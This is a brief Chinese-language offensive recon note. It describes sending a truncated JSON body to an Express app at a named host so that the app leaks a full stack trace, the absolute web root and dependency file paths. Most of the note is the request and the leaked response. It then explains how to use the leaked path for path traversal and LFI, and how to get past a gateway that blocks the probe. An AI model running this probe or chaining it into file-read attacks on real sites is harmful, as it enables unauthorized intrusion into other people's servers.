# 畸形 JSON → Express 完整调用栈 + 绝对路径

## 触发
```
POST /api/anything HTTP/1.1
Host: 50.zz2027.xyz
Content-Type: application/json

{"a":
```

## 响应（节选）
```
HTTP 500
Content-Type: text/html; charset=utf-8

<h1>SyntaxError: Unexpected end of JSON input</h1>
<pre>SyntaxError: Unexpected end of JSON input
    at JSON.parse (&lt;anonymous&gt;)
    at parse (/www/wwwroot/50.zz2027.xyz/node_modules/body-parser/lib/types/json.js:110:19)
    at /www/wwwroot/50.zz2027.xyz/node_modules/express/lib/router/index.js:284:15
    ... 完整栈帧 ...
</pre>
```

## 判据
- 状态码 500（不是 400）；
- body 是 HTML 而非 JSON；
- 栈帧里出现**绝对路径**（本例 `/www/wwwroot/50.zz2027.xyz`）、
  `node_modules` 下的具体文件与行号、内部函数名。

## 价值
- 直接拿到**部署根目录**（宝塔习惯的 `/www/wwwroot/<站点名>`），
  后续路径穿越/任意文件读取/LFI 的路径拼装一次到位；
- 拿到依赖版本线索（`body-parser`/`express` 的具体文件行号可与版本对应）；
- 若栈里出现业务文件名，可推断目录结构与命名，做源码泄露探测。

## 失败常见原因
- 生产模式 `NODE_ENV=production` 且自定义了 `errorHandler` → 只回 `Internal Server Error`，
  本条不成立；
- 网关（nginx）先返回 400 并拦掉 body → 换个能过网关的端点；
- 发 `Content-Type: text/plain` 不触发 JSON 解析器 → 必须 application/json；
- 走代理 → 000 假阴性，`--noproxy '*'`。